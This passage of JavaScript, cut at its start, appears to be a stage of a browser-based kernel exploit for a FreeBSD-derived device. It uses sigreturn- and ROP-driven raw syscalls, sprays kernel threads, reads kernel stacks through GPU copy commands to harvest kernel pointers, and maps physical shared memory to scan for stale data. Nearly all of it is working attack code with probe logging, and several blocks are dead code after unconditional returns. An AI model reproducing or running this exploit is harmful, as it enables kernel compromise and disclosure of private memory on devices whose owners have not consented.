    const p12v2f0L = stage_view.getUint32(RESULT_OFF, true);
    const p12v2f0H = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12v2-ftruncate0', `res=0x${hex32(p12v2f0H)}${hex32(p12v2f0L)}`);
    if (p12v2f0L !== 0 || p12v2f0H !== 0) {
      verdict('P12V2_FTRUNCATE0_FAIL', 'fail');
      return;
    }

    p12_frame(6, p12v2_fd, 0, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);

    // Prepare the first thr_param, then immediately spray thr_new. The
    // children start in libkernel sleep(3600): one-argument, so it parks in
    // the kernel without relying on other argument registers.
    let p12Threads = 0;
    let p12ThrFail = 0;
    let p12ThrFailLo = 0;
    let p12ThrFailHi = 0;
    for (let k = 0; k < P12_THR_N; k++) {
      stage_write64(stage_view, P12_THR_PARAM_OFF + 0x00, p12SleepFn);
      stage_write64(stage_view, P12_THR_PARAM_OFF + 0x08, 3600);
      stage_write64(stage_view, P12_THR_PARAM_OFF + 0x10, p12_stack_base + k * P12_THR_STACK);
      stage_write64(stage_view, P12_THR_PARAM_OFF + 0x18, P12_THR_STACK);
      stage_write64(stage_view, P12_THR_PARAM_OFF + 0x20, 0);
      stage_write64(stage_view, P12_THR_PARAM_OFF + 0x28, 0);
      stage_write64(stage_view, P12_THR_PARAM_OFF + 0x30, 0);
      p12_frame(455, stage.backing + P12_THR_PARAM_OFF, 0x38, 0, 0, 0, 0);
      seed_result(RESULT_OFF);
      seed_result(SIGFAIL_OFF);
      setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
      if (k === 0) probePreWait('p12v2-thr-new');
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const trL = stage_view.getUint32(RESULT_OFF, true);
      const trH = stage_view.getUint32(RESULT_OFF + 4, true);
      if (k === 0) probePost('p12v2-thr-new', `res=0x${hex32(trH)}${hex32(trL)}|sleep=0x${hex64(p12SleepFn)}`);
      if (trL !== 0 || trH !== 0) {
        p12ThrFail = 1;
        p12ThrFailLo = trL;
        p12ThrFailHi = trH;
        break;
      }
      p12Threads++;
    }
    if (p12Threads === 0) {
      verdict('P12_THR_NEW_FAIL|res=0x' + hex32(p12ThrFailHi) + hex32(p12ThrFailLo), 'fail');
      return;
    }

    p12_frame(240, stage.backing + p12_ts_off, 0, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('p12v2-settle');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const p12setL = stage_view.getUint32(RESULT_OFF, true);
    const p12setH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('p12v2-settle', `res=0x${hex32(p12setH)}${hex32(p12setL)}|threads=0x${hex32(p12Threads)}|thrFail=0x${hex32(p12ThrFail)}`);

    let p12KPtrs = 0;
    let p12KSample = '';
    for (let r = 0; r < 4; r++) {
      p12_write_copy_cmd(p12v2_va + r * 0x1000, p12_dst_va, 0x1000);
      p12_frame(54, p12GcL, 0xC0108102, stage.backing + p12_sub_off, 0);
      seed_result(RESULT_OFF);
      seed_result(SIGFAIL_OFF);
      setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
      if (r === 0) probePreWait('p12v2-gpu-read');
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const rdL = stage_view.getUint32(RESULT_OFF, true);
      const rdH = stage_view.getUint32(RESULT_OFF + 4, true);
      if (r === 0) probePost('p12v2-gpu-read', `io=0x${hex32(rdH)}${hex32(rdL)}`);
      if (rdL !== 0 || rdH !== 0) {
        verdict('P12V2_GPU_READ_FAIL|io=0x' + hex32(rdH) + hex32(rdL), 'fail');
        return;
      }
      p12_frame(240, stage.backing + p12_ts_off, 0, 0);
      seed_result(RESULT_OFF);
      seed_result(SIGFAIL_OFF);
      setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
      triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      for (let off = 0; off < 0x1000; off += 8) {
        const hi = stage_view.getUint32(p12_dst_off + off + 4, true);
        const lo = stage_view.getUint32(p12_dst_off + off, true);
        if (hi >= 0xffff8000) {
          p12KPtrs++;
          if (p12KPtrs <= 6) {
            p12KSample += (p12KSample ? ',' : '') + `0x${hex32(hi)}${hex32(lo)}`;
          }
        }
      }
    }
    if (p12KPtrs >= 3) {
      verdict('P12_KSTACK_OK|threads=0x' + hex32(p12Threads) + '|ptrs=0x' + hex32(p12KPtrs) + '|sample=' + p12KSample, 'pass');
      return;
    }
    verdict('P12_KSTACK_MISMATCH|threads=0x' + hex32(p12Threads) + '|ptrs=0x' + hex32(p12KPtrs) + '|sample=' + p12KSample, 'fail');
    return;

    verdict('P12_REACH_OK|shm_fd=0x' + hex32(p12_shm_fd) + '|va=0x' + hex64(p12_va) + '|gc_fd=0x' + hex32(p12GcL), 'pass');
    return;
    verdict('P12_REACH_OK|shm_fd=0x' + hex32(p12_shm_fd) + '|va=0x' + hex64(p12_va) + '|gc_fd=0x' + hex32(p12GcL), 'pass');
    return;

    // [1] Physhm flag-path fd opened first so churn->ftruncate has minimal delay.
    // [1] Physhm flag-path fd opened first so churn->ftruncate has minimal delay.
    reset_srop();
    stage_write64(stage_view, UC_OFF + 0x48, 1);
    stage_write64(stage_view, UC_OFF + 0x50, 2);
    stage_write64(stage_view, UC_OFF + 0x58, 0);
    stage_write64(stage_view, UC_OFF + 0x90, 0);
    stage_write64(stage_view, UC_OFF + 0x68, 0);
    stage_write64(stage_view, UC_OFF + 0x70, 0);
    stage_write64(stage_view, UC_OFF + 0x78, 629);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('physhm-open');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const phLo = stage_view.getUint32(RESULT_OFF, true);
    const phHi = stage_view.getUint32(RESULT_OFF + 4, true);
    const phfLo = stage_view.getUint32(SIGFAIL_OFF, true);
    const phfHi = stage_view.getUint32(SIGFAIL_OFF + 4, true);
    probePost('physhm-open', `res=0x${hex32(phHi)}${hex32(phLo)}|fail=0x${hex32(phfHi)}${hex32(phfLo)}`);
    if (phHi !== 0 || phLo >= 0x80000000) {
      verdict('PHYSHM_OPEN_FAIL|res=0x' + hex32(phHi) + hex32(phLo), 'fail');
      return;
    }
    const physhm_fd = phLo;

    // [0] Sparse page-table churn: map 512MB anon RW, fault one 16KB page per
    // 8MB region via readv(/dev/zero) -> 64 PTE pages + 64 zero data pages,
    // then munmap to return them to the kernel free pool.
    const CHURN_PATH_OFF = 0x11000;
    const CHURN_SIZE = 0x20000000;
    const IOV_OFF = 0x13000;
    const IOV_COUNT = 64;
    const IOV_STRIDE = 0x800000;
    const IOV_LEN = 0x4000;
    const zero_path = '/dev/urandom';
    for (let i = 0; i < zero_path.length; i++) stage_raw[CHURN_PATH_OFF + i] = zero_path.charCodeAt(i);
    stage_raw[CHURN_PATH_OFF + zero_path.length] = 0;

    reset_srop();
    stage_write64(stage_view, UC_OFF + 0x48, stage.backing + CHURN_PATH_OFF);
    stage_write64(stage_view, UC_OFF + 0x78, 5); // open
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('churn-open');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const coLo = stage_view.getUint32(RESULT_OFF, true);
    const coHi = stage_view.getUint32(RESULT_OFF + 4, true);
    const cofLo = stage_view.getUint32(SIGFAIL_OFF, true);
    const cofHi = stage_view.getUint32(SIGFAIL_OFF + 4, true);
    probePost('churn-open', `res=0x${hex32(coHi)}${hex32(coLo)}|fail=0x${hex32(cofHi)}${hex32(cofLo)}`);
    if (coHi !== 0 || coLo >= 0x80000000) {
      verdict('CHURN_OPEN_FAIL|res=0x' + hex32(coHi) + hex32(coLo), 'fail');
      return;
    }
    const churn_fd = coLo;

    reset_srop();
    stage_write64(stage_view, UC_OFF + 0x48, 0);
    stage_write64(stage_view, UC_OFF + 0x50, CHURN_SIZE);
    stage_write64(stage_view, UC_OFF + 0x58, 0x3); // PROT_READ|PROT_WRITE
    stage_write64(stage_view, UC_OFF + 0x60, 0x1002); // rcx -> r10 = MAP_PRIVATE|MAP_ANON
    stage_write64(stage_view, UC_OFF + 0x90, 0x1002);
    stage_write64(stage_view, UC_OFF + 0x68, -1n);
    stage_write64(stage_view, UC_OFF + 0x70, 0);
    stage_write64(stage_view, UC_OFF + 0x78, 0x1dd); // mmap anon
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('churn-mmap');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const cmLo = stage_view.getUint32(RESULT_OFF, true);
    const cmHi = stage_view.getUint32(RESULT_OFF + 4, true);
    const cmfLo = stage_view.getUint32(SIGFAIL_OFF, true);
    const cmfHi = stage_view.getUint32(SIGFAIL_OFF + 4, true);
    probePost('churn-mmap', `res=0x${hex32(cmHi)}${hex32(cmLo)}|fail=0x${hex32(cmfHi)}${hex32(cmfLo)}|len=0x${hex32(CHURN_SIZE)}`);
    if (cmHi === 0xffffffff && cmLo === 0xffffffff) {
      verdict('CHURN_MMAP_FAIL', 'fail');
      return;
    }
    const churn_va = cmLo + cmHi * 4294967296;

    for (let i = 0; i < IOV_COUNT; i++) {
      stage_write64(stage_view, IOV_OFF + i * 16, churn_va + i * IOV_STRIDE);
      stage_write64(stage_view, IOV_OFF + i * 16 + 8, IOV_LEN);
    }
    reset_srop();
    stage_write64(stage_view, UC_OFF + 0x48, churn_fd);
    stage_write64(stage_view, UC_OFF + 0x50, stage.backing + IOV_OFF);
    stage_write64(stage_view, UC_OFF + 0x58, IOV_COUNT);
    stage_write64(stage_view, UC_OFF + 0x78, 0x78); // readv
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('churn-readv');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const cfLo = stage_view.getUint32(RESULT_OFF, true);
    const cfHi = stage_view.getUint32(RESULT_OFF + 4, true);
    const cffLo = stage_view.getUint32(SIGFAIL_OFF, true);
    const cffHi = stage_view.getUint32(SIGFAIL_OFF + 4, true);
    probePost('churn-readv', `res=0x${hex32(cfHi)}${hex32(cfLo)}|fail=0x${hex32(cffHi)}${hex32(cffLo)}|iov=${IOV_COUNT}|len=0x${hex32(IOV_LEN)}`);
    if (cfLo !== IOV_COUNT * IOV_LEN || cfHi !== 0) {
      verdict('CHURN_READV_FAIL|res=0x' + hex32(cfHi) + hex32(cfLo), 'fail');
      return;
    }

    reset_srop();
    stage_write64(stage_view, UC_OFF + 0x48, churn_va);
    stage_write64(stage_view, UC_OFF + 0x50, CHURN_SIZE);
    stage_write64(stage_view, UC_OFF + 0x78, 0x49); // munmap
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('churn-munmap');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const cuLo = stage_view.getUint32(RESULT_OFF, true);
    const cuHi = stage_view.getUint32(RESULT_OFF + 4, true);
    const cufLo = stage_view.getUint32(SIGFAIL_OFF, true);
    const cufHi = stage_view.getUint32(SIGFAIL_OFF + 4, true);
    probePost('churn-munmap', `res=0x${hex32(cuHi)}${hex32(cuLo)}|fail=0x${hex32(cufHi)}${hex32(cufLo)}|va=0x${hex64(churn_va)}`);
    if (cuLo !== 0 || cuHi !== 0) {
      verdict('CHURN_MUNMAP_FAIL|res=0x' + hex32(cuHi) + hex32(cuLo), 'fail');
      return;
    }

    // [2] ftruncate(fd, 0x100000) -> allocate sixty-four 16KB physhm pages.
    reset_srop();
    stage_write64(stage_view, UC_OFF + 0x48, physhm_fd);
    stage_write64(stage_view, UC_OFF + 0x50, 0x100000);
    stage_write64(stage_view, UC_OFF + 0x58, 0);
    stage_write64(stage_view, UC_OFF + 0x78, 0x1e0); // ftruncate
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('ftruncate');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const ftLo = stage_view.getUint32(RESULT_OFF, true);
    const ftHi = stage_view.getUint32(RESULT_OFF + 4, true);
    const ftfLo = stage_view.getUint32(SIGFAIL_OFF, true);
    const ftfHi = stage_view.getUint32(SIGFAIL_OFF + 4, true);
    probePost('ftruncate', `res=0x${hex32(ftHi)}${hex32(ftLo)}|fail=0x${hex32(ftfHi)}${hex32(ftfLo)}|fd=0x${hex32(phLo)}`);
    if (ftLo !== 0 || ftHi !== 0) {
      verdict('FTRUNCATE_FAIL|res=0x' + hex32(ftHi) + hex32(ftLo), 'fail');
      return;
    }

    // [3] mmap the full 64-page physhm object at an arbitrary VA
    // (0, 0x100000, PROT_RW|0x30, MAP_SHARED, fd, 0).
    reset_srop();
    stage_write64(stage_view, UC_OFF + 0x48, 0);
    stage_write64(stage_view, UC_OFF + 0x50, 0x100000);
    stage_write64(stage_view, UC_OFF + 0x58, 0x33);
    stage_write64(stage_view, UC_OFF + 0x60, 0x1); // rcx -> r10 = MAP_SHARED
    stage_write64(stage_view, UC_OFF + 0x90, 0x1);
    stage_write64(stage_view, UC_OFF + 0x68, physhm_fd);
    stage_write64(stage_view, UC_OFF + 0x70, 0);
    stage_write64(stage_view, UC_OFF + 0x78, 0x1dd); // mmap
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('mmap');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const mmLo = stage_view.getUint32(RESULT_OFF, true);
    const mmHi = stage_view.getUint32(RESULT_OFF + 4, true);
    const mmfLo = stage_view.getUint32(SIGFAIL_OFF, true);
    const mmfHi = stage_view.getUint32(SIGFAIL_OFF + 4, true);
    probePost('mmap', `res=0x${hex32(mmHi)}${hex32(mmLo)}|fail=0x${hex32(mmfHi)}${hex32(mmfLo)}|fd=0x${hex32(phLo)}`);
    if (mmHi === 0xffffffff && mmLo === 0xffffffff) {
      verdict('MMAP_FAIL|fd=0x' + hex32(phLo), 'fail');
      return;
    }
    const map_va = mmLo + mmHi * 4294967296;

    // [4] Scan the first 32 of the 64 physhm pages (the CSS read oracle has a 256-cycle budget).
    let stale_nz = 0;
    let stale_summary = '';
    let scan_err = '';
    for (let p = 0; p < 32; p++) {
      let chunk;
      try {
        chunk = read_memory(map_va + p * 0x4000, 0x100, 'PHYSHM_PAGE_' + p);
      } catch (e) {
        scan_err = String((e && e.message) || e).slice(0, 120);
        break;
      }
      let pnz = 0;
      for (let i = 0; i < chunk.length; i++) {
        if (chunk[i] !== 0) pnz++;
      }
      if (pnz > 0) {
        stale_nz += pnz;
        if (stale_summary.length < 1500) {
          const q0 = read_qword(chunk, 0);
          stale_summary += `p${p}:nz=${pnz}:q0=${hex64(q0)};`;
        }
      }
    }
    if (scan_err) {
      verdict('PHYSHM_SCAN_FAIL|' + scan_err, 'fail');
      return;
    }
    if (stale_nz === 0) {
      verdict('PHYSHM_STALE_ZERO|fd=0x' + hex32(phLo) + '|va=0x' + hex64(map_va), 'pass');
      return;
    }
    verdict('PHYSHM_STALE_DATA|fd=0x' + hex32(phLo) + '|va=0x' + hex64(map_va) + '|nz=' + stale_nz + '|' + stale_summary, 'pass');
    return;
    // Second SROP: read(fd, stage+READ_BUF_OFF, 16) -> expect 16 zero bytes.
    const opened_fd = opLo + opHi * 4294967296;
    for (let i = 0; i < 16; i++) stage_write64(stage_view, SIG_RSP_OFF + i * 8, targets.ret);
    writeStackTail(SIG_RSP_OFF + 0x80, RESULT_OFF);
    writeSigTail(SIG_CALL_RBP, SIGFAIL_OFF);
    writeSigTail(SIG_RESTORE_RBP, RESULT_OFF);
    for (let i = 0; i < uc_backup.length; i++) stage_raw[UC_OFF + i] = uc_backup[i];
    stage_write64(stage_view, UC_OFF + 0x48, opened_fd);
    stage_write64(stage_view, UC_OFF + 0x50, stage.backing + READ_BUF_OFF);
    stage_write64(stage_view, UC_OFF + 0x58, 16);
    stage_write64(stage_view, UC_OFF + 0x78, 0x3); // read
    stage_write64(stage_view, UC_OFF + 0x88, stage.backing + SIG_RESTORE_RBP);
    stage_write64(stage_view, UC_OFF + 0xE0, trampoline);
    stage_write64(stage_view, UC_OFF + 0xF8, stage.backing + SIG_RSP_OFF);
    stage_write64(stage_view, UC_OFF + 0x110, 0x10000);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('sigret-read');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const rdLo = stage_view.getUint32(RESULT_OFF, true);
    const rdHi = stage_view.getUint32(RESULT_OFF + 4, true);
    const rdfLo = stage_view.getUint32(SIGFAIL_OFF, true);
    const rdfHi = stage_view.getUint32(SIGFAIL_OFF + 4, true);
    probePost('sigret-read', `res=0x${hex32(rdHi)}${hex32(rdLo)}|fail=0x${hex32(rdfHi)}${hex32(rdfLo)}|buf=0x${hex64(stage.backing + READ_BUF_OFF)}`);
    if (rdLo !== 16 || rdHi !== 0) {
      verdict('READ_FAIL|res=0x' + hex32(rdHi) + hex32(rdLo), 'fail');
      return;
    }
    let read_zero = true;
    for (let i = 0; i < 16; i++) {
      if (stage_raw[READ_BUF_OFF + i] !== 0) read_zero = false;
    }
    if (!read_zero) {
      verdict('READ_BUFFER_FAIL', 'fail');
      return;
    }
    // Third SROP: close(fd).
    for (let i = 0; i < 16; i++) stage_write64(stage_view, SIG_RSP_OFF + i * 8, targets.ret);
    writeStackTail(SIG_RSP_OFF + 0x80, RESULT_OFF);
    writeSigTail(SIG_CALL_RBP, SIGFAIL_OFF);
    writeSigTail(SIG_RESTORE_RBP, RESULT_OFF);
    for (let i = 0; i < uc_backup.length; i++) stage_raw[UC_OFF + i] = uc_backup[i];
    stage_write64(stage_view, UC_OFF + 0x48, opened_fd);
    stage_write64(stage_view, UC_OFF + 0x50, 0);
    stage_write64(stage_view, UC_OFF + 0x58, 0);
    stage_write64(stage_view, UC_OFF + 0x78, 0x6); // close
    stage_write64(stage_view, UC_OFF + 0x88, stage.backing + SIG_RESTORE_RBP);
    stage_write64(stage_view, UC_OFF + 0xE0, trampoline);
    stage_write64(stage_view, UC_OFF + 0xF8, stage.backing + SIG_RSP_OFF);
    stage_write64(stage_view, UC_OFF + 0x110, 0x10000);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('sigret-close');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const clLo = stage_view.getUint32(RESULT_OFF, true);
    const clHi = stage_view.getUint32(RESULT_OFF + 4, true);
    const clfLo = stage_view.getUint32(SIGFAIL_OFF, true);
    const clfHi = stage_view.getUint32(SIGFAIL_OFF + 4, true);
    probePost('sigret-close', `res=0x${hex32(clHi)}${hex32(clLo)}|fail=0x${hex32(clfHi)}${hex32(clfLo)}|fd=0x${hex32(opHi)}${hex32(opLo)}`);
    if (clLo !== 0 || clHi !== 0) {
      verdict('CLOSE_FAIL|res=0x' + hex32(clHi) + hex32(clLo), 'fail');
      return;
    }
    verdict('OPEN_READ_CLOSE_OK|fd=0x' + hex32(opHi) + hex32(opLo) + '|read=16|close=0', 'pass');
    return;

    restore_cf_clients();
    graph_snapshot = null;
    arw_handoff.properties_context.setLineDash(DASH);
    if (stage_set.delete(stage_face) !== true || stage_set.has(stage_face) === true) throw new Error('STAGE_FACE_DETACH');
    stage_added = false;

    verdict('PROBE_DONE', 'pass');
  } catch (error) {
    try {
      restore_cf_clients();
    } catch (ignore_cf_restore) {}
    try {
      disarm_stage();
    } catch (ignore_disarm) {}
    if (graph_snapshot) {
      try {
        restore_carrier(graph_snapshot);
      } catch (ignore_restore) {}
    }
    try {
      arw_handoff.properties_context.setLineDash(DASH);
    } catch (ignore_dash) {}
    if (target_added) {
      try {
        stage_set.delete(target);
      } catch (ignore_target) {}
    }
    if (stage_added) {
      try {
        stage_set.delete(stage_face);
      } catch (ignore_stage) {}
    }
    verdict('STAGE_STOP|' + String((error && error.message) || error).slice(0, 160), 'fail');
  }
}
//#endregion
